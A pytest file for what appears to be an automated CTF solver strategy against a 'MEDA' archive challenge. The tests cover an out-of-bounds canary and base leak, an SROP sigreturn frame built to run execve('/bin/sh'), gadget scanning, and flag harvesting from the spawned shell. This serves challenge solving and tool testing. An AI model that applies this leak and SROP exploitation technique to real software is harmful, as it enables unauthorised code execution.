"""Tests for strat_meda (Phase 55): MEDA archive OOB leak + SROP chain.

Fixtures:
- ``_build_meda_elf`` builds a minimal ELF64 PIE x86-64 image carrying the
  MEDA menu anchor strings and (optionally) the SROP gadget byte patterns
  inside one exec PT_LOAD, so the gate and its gadget self-verification run
  without the pack binary.
- ``_synthetic_leak`` crafts the 0x100 OOB dump the stage-1 entry produces
  (canary / saved rbp / return-into-main at the documented leak offsets),
  so ``parse_leak`` correctness is checked on known bytes.
- Solver flow (marker parsing, staged-dummy exclusion, flag-file harvest)
  runs against a fake ``run_script`` and a stubbed ``_stage_workdir``.
- A parity test execs the emitted driver (import-safe) and compares its
  in-driver package builders against the module ports byte-for-byte.

The pack integration test at the bottom re-verifies the gadgets against
the real pack binary (override with MEDA_PACK_DIR) - this is the check the
generic rop_syscall scanner missed.
"""

from __future__ import annotations

import os
import shutil
import struct
from pathlib import Path

import pytest

from triage_web.autopwn import registry, strat_meda
from triage_web.autopwn.runner import ProcResult
from triage_web.autopwn.strat_meda import (
    MedaResult,
    MedaSpec,
    build_driver_script,
    build_stream,
    build_window,
    entry,
    fnv1a32,
    leak_package,
    package,
    parse_leak,
    plan_score,
    read_signature,
    rop_package,
)

_PACK_BIN = Path(
    os.environ.get("MEDA_PACK_DIR", r"C:\Users\root\Desktop\smd_cc_challenge_pack\smd-cc-pack\challenges\meda\meda")
)

p64 = lambda v: struct.pack("<Q", v)  # noqa: E731 - fixture brevity


# --------------------------------------------------------------------------
# fixtures
# --------------------------------------------------------------------------
_ANCHOR_BLOB = b"".join(strat_meda._ANCHORS)


def _build_meda_elf(gadgets: bool = True, anchors: bool = True) -> tuple[bytes, int]:
    body = (_ANCHOR_BLOB if anchors else b"no menu here") + b"\x90" * 16
    pop_at = len(body)
    if gadgets:
        body += b"\x58\xc3" + b"\x90" * 8 + b"\x0f\x05\xc3"
    ident = b"\x7fELF\x02\x01\x01" + b"\x00" * 9
    eh = struct.pack("<16sHHIQQQIHHHHHH", ident, 3, 62, 1, 0x100, 64, 0, 0, 64, 56, 1, 0, 0, 0)
    filesz = 64 + 56 + len(body)
    ph = struct.pack("<IIQQQQQQ", 1, 5, 0, 0, 0, filesz, 0, 0x1000)  # exec PT_LOAD at vaddr 0
    return eh + ph + body, pop_at


def _write_meda_elf(tmp_path: Path, name: str = "meda", **kw) -> tuple[str, int]:
    raw, pop_at = _build_meda_elf(**kw)
    p = tmp_path / name
    p.write_bytes(raw)
    return str(p), pop_at


def _synthetic_leak(
    *, canary: bytes | None = None, rbp_main: int = 0x7FFD12345000, base: int = 0x55E400000000
) -> bytes:
    canary = canary if canary is not None else bytes([0, 1, 2, 3, 4, 5, 6, 7])
    leak = bytearray(b"A" * 0x100)
    leak[9:17] = canary
    leak[0x11:0x19] = p64(rbp_main)
    leak[0x19:0x21] = p64(base + strat_meda._RET_INTO_MAIN)
    return bytes(leak)


def _view(path: str, fmt: str = "ELF", arch: str = "x86_64", bits: int = 64):
    return registry.StaticView(
        path=path,
        fmt=fmt,
        arch=arch,
        bits=bits,
        imports=frozenset(),
        func_names=frozenset(),
        strings_lc="",
        wins=(),
        smc_reason=None,
    )


class _Recorder:
    def __init__(self, out: bytes, rc: int = 0) -> None:
        self.out = out
        self.rc = rc
        self.calls: list[dict[str, object]] = []

    def __call__(self, script, *, timeout=0.0, net=False, cancel=None, **_kw):
        self.calls.append({"script": script, "timeout": timeout, "net": net})
        return ProcResult(self.rc, self.out, b"", False, 1.0, "fake")


# --------------------------------------------------------------------------
# archive builders (port of the pack solver)
# --------------------------------------------------------------------------
def test_fnv1a32_known_vectors() -> None:
    assert fnv1a32(b"") == 0x811C9DC5
    assert fnv1a32(b"a") == 0xE40C292C
    assert fnv1a32(b"foobar") == 0xBF9CF968


def test_entry_layout() -> None:
    ent = entry(b"a.txt", 0, 0x3FF, 0x100, 0x100)
    assert len(ent) == 29
    assert ent[:16] == b"a.txt" + b"\x00" * 11
    assert ent[16] == 0
    assert struct.unpack_from("<III", ent, 17) == (0x3FF, 0x100, 0x100)
    with pytest.raises(AssertionError):
        entry(b"x" * 16, 0, 0, 0, 0)  # name must fit with a NUL


def test_package_header_and_padding() -> None:
    pkg = package([entry(b"a.txt", 0, 0x3FF, 0x100, 0x100)], pad_to=0x400)
    assert len(pkg) == 0x400
    n, total, fnv = struct.unpack_from("<BII", pkg, 4)
    assert n == 1
    assert total == 0x400
    assert fnv == fnv1a32(pkg[13 : 13 + 29])
    assert pkg[42:] == b"A" * (0x400 - 42)  # filler to the padded size
    unpadded = package([entry(b"a", 0, 1, 2, 3), entry(b"b", 1, 4, 5, 6)])
    # Faithful-port quirk: total = hdr + body is computed before the pad fill,
    # so the unpadded form is 129 bytes and its header total field says 129.
    assert len(unpadded) == 129
    assert struct.unpack_from("<I", unpadded, 5)[0] == 129  # header total field


def test_leak_package_geometry() -> None:
    pkg = leak_package()
    assert len(pkg) == 0x400
    ent = pkg[13:42]
    assert struct.unpack_from("<III", ent, 17) == (0x3FF, 0x100, 0x100)


def test_parse_leak_synthetic() -> None:
    canary = bytes([0, 0xDE, 0xAD, 0xBE, 0xEF, 1, 2, 3])
    parsed = parse_leak(_synthetic_leak(canary=canary))
    assert parsed is not None
    got_canary, rbp_main, ret_main, base = parsed
    assert got_canary == canary
    assert rbp_main == 0x7FFD12345000
    assert base == 0x55E400000000
    assert ret_main == base + strat_meda._RET_INTO_MAIN


@pytest.mark.parametrize(
    "kwargs",
    [
        {"canary": bytes([0x41, 1, 2, 3, 4, 5, 6, 7])},  # canary NUL check
        {"rbp_main": 0},
        {"base": 0x55E400000123},  # derived base not page-aligned
    ],
)
def test_parse_leak_rejects(kwargs) -> None:
    assert parse_leak(_synthetic_leak(**kwargs)) is None
    assert parse_leak(b"A" * 0x20) is None  # too short


def test_window_layout() -> None:
    canary = bytes([0, *list(range(1, 8))])
    rbp_main = 0x7FFD12345000
    pop_rax, syscall = 0x300EB, 0x182B6
    w, out = build_window(canary, rbp_main, 0x55E400000000, pop_rax, syscall)
    assert out == rbp_main - strat_meda._OUT_DELTA
    assert len(w) == 0xF0
    assert w[0x00:0x08] == b"/bin/sh\x00"
    assert struct.unpack_from("<Q", w, 0x08)[0] == 15  # rt_sigreturn
    assert struct.unpack_from("<Q", w, 0x10)[0] == syscall
    argv, envp = out + 0x18, out + 0x20
    assert struct.unpack_from("<Q", w, 0x18)[0] == out  # argv[0] -> "/bin/sh"
    assert struct.unpack_from("<Q", w, 0x20)[0] == 0  # argv[1]/envp[0] = NULL
    assert w[0x68:0x70] == canary  # -> out[0x108]
    assert struct.unpack_from("<Q", w, 0x70)[0] == 0  # fake saved rbp
    assert struct.unpack_from("<Q", w, 0x78)[0] == pop_rax  # -> ret addr
    # sigcontext: rdi/rsi/rdx/rax/rip/eflags/cs+ss
    assert struct.unpack_from("<Q", w, 0x80)[0] == out
    assert struct.unpack_from("<Q", w, 0x88)[0] == argv
    assert struct.unpack_from("<Q", w, 0xA0)[0] == envp
    assert struct.unpack_from("<Q", w, 0xA8)[0] == 59  # execve
    assert struct.unpack_from("<Q", w, 0xC0)[0] == syscall
    assert struct.unpack_from("<Q", w, 0xC8)[0] == 0x202
    assert struct.unpack_from("<Q", w, 0xD0)[0] == 0x33 | (0x2B << 48)


def test_stream_structure() -> None:
    w, _out = build_window(bytes(8), 0x7FFD12345000, 0x55E400000000, 0x300EB, 0x182B6)
    stream = build_stream(w)
    literals = 15 * 17
    assert len(stream) == literals + 4 + 9 + 4
    for i in range(15):
        assert stream[i * 17] == 0x0F  # literal token, 16 bytes
    assert stream[literals : literals + 4] == b"\x2f" + struct.pack("<H", 0xA0) + b"\x20"
    assert stream[literals + 5 : literals + 13] == p64(15)
    assert stream[literals + 13 : literals + 17] == b"\x2f" + struct.pack("<H", 0x118) + b"\xe8"


def test_rop_package_layout() -> None:
    canary = bytes([0, *list(range(1, 8))])
    base, rbp_main = 0x55E400000000, 0x7FFD12345000
    pkg = rop_package(canary, rbp_main, base, 0x300EB, 0x182B6)
    assert pkg[:4] == b"MEDA"
    assert pkg[4] == 1
    total, fnv = struct.unpack_from("<II", pkg, 5)
    ent = pkg[13:42]
    assert total == len(pkg)
    assert fnv == fnv1a32(ent)
    assert ent[:16].rstrip(b"\x00") == b"pwn.bin"
    assert ent[16] == 1  # token-type entry for the overflow stream
    assert struct.unpack_from("<III", ent, 17) == (42, len(pkg) - 42, 0x100)
    w, _out = build_window(canary, rbp_main, base, 0x300EB, 0x182B6)
    assert pkg[42:] == build_stream(w)


def test_driver_parity_with_module(tmp_path: Path) -> None:
    """The in-driver rebuild must produce the same bytes as the module port."""
    spec = MedaSpec(pop_rax=0x300EB, syscall=0x182B6)
    script = build_driver_script("/opt/triage/meda", spec)
    ns: dict[str, object] = {"__name__": "not_main"}
    exec(compile(script, "driver", "exec"), ns)  # noqa: S102 - our own template
    canary = bytes([0, *list(range(1, 8))])
    base, rbp_main = 0x55E400000000, 0x7FFD12345000
    assert ns["fnv1a32"](b"foobar") == fnv1a32(b"foobar")
    assert ns["leak_package"]() == leak_package()
    driver_pkg = ns["build_stream"](canary, rbp_main, base)
    module_pkg = rop_package(canary, rbp_main, base, base + spec.pop_rax, base + spec.syscall)
    assert driver_pkg == module_pkg


# --------------------------------------------------------------------------
# gate: signature + gadget self-verification
# --------------------------------------------------------------------------
def test_gate_accepts_and_verifies_gadgets(tmp_path: Path) -> None:
    path, pop_at = _write_meda_elf(tmp_path)
    spec, why = read_signature(path)
    assert spec is not None, why
    assert why == ""
    assert isinstance(spec, MedaSpec)
    assert spec.pop_rax == 120 + pop_at  # eh(64) + phdr(56) precede the body
    raw = Path(path).read_bytes()
    assert raw[spec.pop_rax : spec.pop_rax + 2] == b"\x58\xc3"
    assert raw[spec.syscall : spec.syscall + 3] == b"\x0f\x05\xc3"


@pytest.mark.parametrize(
    ("kw", "fragment"),
    [
        ({"gadgets": False}, "no SROP gadgets"),
        ({"anchors": False}, "MEDA menu string"),
    ],
)
def test_gate_declines_honestly(tmp_path: Path, kw, fragment: str) -> None:
    path, _pop_at = _write_meda_elf(tmp_path, **kw)
    spec, why = read_signature(path)
    assert spec is None
    assert fragment in why


@pytest.mark.parametrize(
    ("mutate", "fragment"),
    [
        (lambda b: b"MZ" + b[2:], "not an ELF image"),
        (lambda b: b[:4] + b"\x01\x01\x01" + b[7:], "not a little-endian ELF64"),
        (lambda b: b[:16] + struct.pack("<H", 2) + b[18:], "not a static-PIE image"),
        (lambda b: b[:18] + struct.pack("<H", 183) + b[20:], "not x86-64"),
    ],
)
def test_gate_declines_shape(tmp_path: Path, mutate, fragment: str) -> None:
    p = tmp_path / "meda"
    p.write_bytes(mutate(_build_meda_elf()[0]))
    spec, why = read_signature(str(p))
    assert spec is None
    assert fragment in why


def test_gate_declines_unreadable(tmp_path: Path) -> None:
    spec, why = read_signature(str(tmp_path / "absent.bin"))
    assert spec is None
    assert "unreadable target" in why


# --------------------------------------------------------------------------
# driver emission
# --------------------------------------------------------------------------
def test_driver_script_emission(tmp_path: Path) -> None:
    spec = MedaSpec(pop_rax=0x300EB, syscall=0x182B6)
    script = build_driver_script("/opt/triage/meda", spec, ret_into_main=0x849A)
    assert "@TARGET@" not in script
    assert "@POP_RAX@" not in script
    assert "@SYSCALL@" not in script
    assert "@RET_MAIN@" not in script
    assert "POP_RAX_RET = 0x300eb" in script
    assert "SYSCALL_RET = 0x182b6" in script
    assert "RET_INTO_MAIN = 0x849a" in script
    for marker in (
        "MEDA_BASE",
        "MEDA_CANARY",
        "MEDA_FAIL",
        "TRIAGE_SHELL_BEGIN",
        "TRIAGE_SHELL_END",
        "MEDA_SHELL_OK",
        "MEDA_SHELL_MISSING",
        "TRIAGE_PWNED_",
    ):
        assert marker in script
    for menu in (
        "meda/recovery> ",
        "Archive image size: ",
        "Directory entry: ",
        "--- BEGIN RECOVERED DATA ---",
        "--- END RECOVERED DATA ---",
    ):
        assert menu in script
    assert "canary check failed" in script  # runtime geometry refusals
    assert "not page-aligned" in script
    assert "__main__" in script  # import-safe


# --------------------------------------------------------------------------
# solver flow against a fake run_script
# --------------------------------------------------------------------------
def _solve_with(
    monkeypatch,
    tmp_path: Path,
    out: bytes,
    rc: int = 0,
    staged: str | None = "flag{staged_dummy}",
    real_flags: list[Path] | None = None,
) -> tuple[MedaResult, _Recorder]:
    gate_path, _pop_at = _write_meda_elf(tmp_path)
    if real_flags is None:
        real_flags = []
    monkeypatch.setattr(strat_meda, "_stage_workdir", lambda src: (tmp_path, tmp_path / "meda", staged, real_flags))
    rec = _Recorder(out, rc)
    monkeypatch.setattr(strat_meda, "run_script", rec)
    res = strat_meda.solve_meda(gate_path, timeout=30.0)
    return res, rec


_SHELL_OUT = b"MEDA_BASE: 0x55e400000000\nTRIAGE_SHELL_BEGIN\nuid=0\nTRIAGE_PWNED_42\nTRIAGE_SHELL_END\nMEDA_SHELL_OK\n"


def test_solve_recovers_flag_from_output(monkeypatch, tmp_path: Path) -> None:
    out = _SHELL_OUT + b"SMDCC{real_one}\n"
    res, rec = _solve_with(monkeypatch, tmp_path, out, staged=None)
    assert res.ok
    assert res.flag == "SMDCC{real_one}"
    assert res.base == 0x55E400000000
    assert res.shell
    assert "leak + SROP chain executed (base 0x55e400000000)" in res.reason
    assert rec.calls and rec.calls[0]["net"] is True  # loopback island (bwrap $HOME quirk)


def test_solve_surfaces_driver_failure(monkeypatch, tmp_path: Path) -> None:
    out = b"MEDA_FAIL: canary check failed (4141414141414141) - wrong build geometry\n"
    res, _rec = _solve_with(monkeypatch, tmp_path, out, rc=1)
    assert not res.ok
    assert res.reason.startswith("chain aborted:")
    assert "canary check failed" in res.reason


def test_solve_reports_missing_shell(monkeypatch, tmp_path: Path) -> None:
    out = b"MEDA_BASE: 0x55e400000000\nMEDA_SHELL_MISSING\n"
    res, _rec = _solve_with(monkeypatch, tmp_path, out, staged=None)
    assert not res.ok
    assert "shell probe did not confirm" in res.reason


def test_solve_excludes_staged_dummy(monkeypatch, tmp_path: Path) -> None:
    out = _SHELL_OUT + b"flag{staged_dummy}\n"
    res, _rec = _solve_with(monkeypatch, tmp_path, out, staged="flag{staged_dummy}")
    assert not res.ok
    assert res.flag is None
    assert "staged dummy (excluded)" in res.reason
    assert "deployment image" in res.reason


def test_solve_harvests_real_flag_file(monkeypatch, tmp_path: Path) -> None:
    flag_file = tmp_path / "flag"
    flag_file.write_text("SMDCC{from_file}\n", encoding="utf-8")
    res, _rec = _solve_with(monkeypatch, tmp_path, _SHELL_OUT, staged=None, real_flags=[flag_file])
    assert res.ok
    assert res.flag == "SMDCC{from_file}"
    assert "flag from flag" in res.reason


def test_solve_gate_short_circuits(monkeypatch, tmp_path: Path) -> None:
    path, _pop_at = _write_meda_elf(tmp_path, gadgets=False)
    rec = _Recorder(b"")
    monkeypatch.setattr(strat_meda, "run_script", rec)
    res = strat_meda.solve_meda(path, timeout=10.0)
    assert not res.ok
    assert "no SROP gadgets" in res.reason
    assert rec.calls == []  # never ran anything


def test_stage_workdir_prefers_real_flags(tmp_path: Path) -> None:
    src = tmp_path / "meda"
    src.write_bytes(_build_meda_elf()[0])
    (tmp_path / "flag").write_text("SMDCC{pack}\n", encoding="utf-8")
    work, bin_copy, staged, real_flags = strat_meda._stage_workdir(src)
    assert staged is None
    assert [p.name for p in real_flags] == ["flag"]
    assert bin_copy.name == "meda"
    assert bin_copy.read_bytes() == src.read_bytes()
    assert (work / "flag").read_text(encoding="utf-8").strip() == "SMDCC{pack}"


def test_stage_workdir_stages_dummy(monkeypatch, tmp_path: Path) -> None:
    src = tmp_path / "meda"
    src.write_bytes(_build_meda_elf()[0])
    staged_dir = tmp_path / "staged"

    def fake_stage(_src, *, force=False):
        staged_dir.mkdir()
        (staged_dir / "flag").write_text("flag{dummy_123}\n", encoding="utf-8")
        (staged_dir / "flag.txt").write_text("flag{dummy_123}\n", encoding="utf-8")
        shutil.copy2(src, staged_dir / src.name)
        return staged_dir

    monkeypatch.setattr(strat_meda, "stage_dummy_flag", fake_stage)
    _work, bin_copy, staged, real_flags = strat_meda._stage_workdir(src)
    assert staged == "flag{dummy_123}"
    assert real_flags == []
    assert bin_copy.parent == staged_dir


# --------------------------------------------------------------------------
# plan score + run glue
# --------------------------------------------------------------------------
def test_plan_score_accepts(tmp_path: Path) -> None:
    path, _pop_at = _write_meda_elf(tmp_path)
    row = plan_score(_view(path))
    assert row is not None
    score, why = row
    assert score == 44
    assert "MEDA" in why
    assert "SROP" in why


@pytest.mark.parametrize(
    ("kwargs",),
    [
        ({"fmt": "PE"},),
        ({"bits": 32},),
        ({"arch": "arm64"},),
    ],
)
def test_plan_score_declines_shape(tmp_path: Path, kwargs) -> None:
    path, _pop_at = _write_meda_elf(tmp_path)
    assert plan_score(_view(path, **kwargs)) is None


def test_plan_score_declines_without_gadgets(tmp_path: Path) -> None:
    path, _pop_at = _write_meda_elf(tmp_path, gadgets=False)
    assert plan_score(_view(path)) is None


def test_run_declines_remote(tmp_path: Path) -> None:
    path, _pop_at = _write_meda_elf(tmp_path)
    ctx = registry.RunCtx(path=path, flag_pattern=None, remaining=10.0, remote="host:9999")
    attempt = strat_meda.run_meda(ctx)
    assert not attempt.ok
    assert "local binary only" in attempt.detail


def test_run_honest_gate_decline(tmp_path: Path) -> None:
    path, _pop_at = _write_meda_elf(tmp_path, anchors=False)
    ctx = registry.RunCtx(path=path, flag_pattern=None, remaining=10.0)
    attempt = strat_meda.run_meda(ctx)
    assert not attempt.ok
    assert "MEDA menu string" in attempt.detail


# --------------------------------------------------------------------------
# registry wiring
# --------------------------------------------------------------------------
def test_registry_wiring() -> None:
    names = [s.name for s in registry.STRATEGIES]
    assert names[-5] == "meda"  # wired in listed order: meda, then medisplay; Phase 56 tail trails
    assert names[-4] == "medisplay"
    assert names[-3:] == ["fmt_write", "one_gadget", "partial_overwrite"]
    assert len(names) == len(set(names))
    meda_strategy = registry._BY_NAME["meda"]
    assert meda_strategy.score is registry._score_meda
    assert meda_strategy.run is registry._run_meda
    assert meda_strategy.remote_capable is False


def test_registry_strategy_direct_use(tmp_path: Path) -> None:
    meda_strategy = registry._BY_NAME["meda"]
    path, _pop_at = _write_meda_elf(tmp_path)
    row = meda_strategy.score(_view(path))
    assert row is not None and row[0] == 44
    other = tmp_path / "plain"
    other.write_bytes(b"#!/bin/sh\n")
    ctx = registry.RunCtx(path=str(other), flag_pattern=None, remaining=10.0)
    attempt = meda_strategy.run(ctx)
    assert not attempt.ok


# --------------------------------------------------------------------------
# pack integration (skipped unless the pack checkout exists)
# --------------------------------------------------------------------------
@pytest.mark.skipif(not _PACK_BIN.exists(), reason="smd-cc-pack meda checkout not present")
def test_pack_binary_gadgets_verify() -> None:
    """Gadget self-verification against the real static-PIE build.

    This is the check the generic rop_syscall scanner missed: a static-PIE
    text has no pop rdi/rsi/rdx;ret, but SROP needs none of those.
    """
    spec, why = read_signature(str(_PACK_BIN))
    assert spec is not None, why
    raw = _PACK_BIN.read_bytes()
    assert raw[spec.pop_rax : spec.pop_rax + 2] == strat_meda._POP_RAX_BYTES
    assert raw[spec.syscall : spec.syscall + 3] == strat_meda._SYSCALL_BYTES
